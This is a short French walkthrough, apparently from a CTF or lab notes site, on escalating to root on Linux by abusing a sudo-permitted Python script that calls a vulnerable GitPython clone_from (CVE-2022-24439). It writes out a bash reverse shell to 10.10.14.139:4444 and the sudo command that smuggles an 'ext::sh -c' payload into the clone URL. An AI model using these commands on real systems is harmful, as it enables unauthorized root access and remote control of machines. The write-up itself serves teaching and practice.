---
icon: terminal
---

# Sudo (GitPython) - Élévation de privilèges Linux

En exécutant la commande `sudo -l`, on découvre que nous avons la possibilité d'exécuter un script en tant que **root**.

<figure><img src="../../.gitbook/assets/image (1470).png" alt=""><figcaption></figcaption></figure>

Une version vulnérable de la bibliothèque Git, identifiée par la fonction `clone_from`, est présente. En affichant la liste des packages Python avec `pip3 list`, on remarque que **GitPython 3.1.29** est installé, une version connue pour la vulnérabilité **CVE-2022-24439**, qui permet l'exécution de code arbitraire. Cette faille peut être exploitée ainsi :

<figure><img src="../../.gitbook/assets/image (1471).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/gitpython-developers/GitPython/issues/1515" %}

Nous allons créer un script d'exploit dans le répertoire temporaire pour obtenir un reverse shell :

```bash
bash -i >& /dev/tcp/10.10.14.139/4444 0>&1
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (1475).png" alt=""><figcaption></figcaption></figure></div>

Ensuite, sur notre machine, nous écoutons sur le port 4444 à l'aide de **netcat**

<figure><img src="../../.gitbook/assets/image (1474).png" alt="" width="502"><figcaption></figcaption></figure>

Enfin, nous exécutons le binaire avec **sudo**, en y ajoutant notre payload:

```
ext::sh -c bash% /tmp/shell
```

{% code overflow="wrap" fullWidth="true" %}
```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell'
```
{% endcode %}
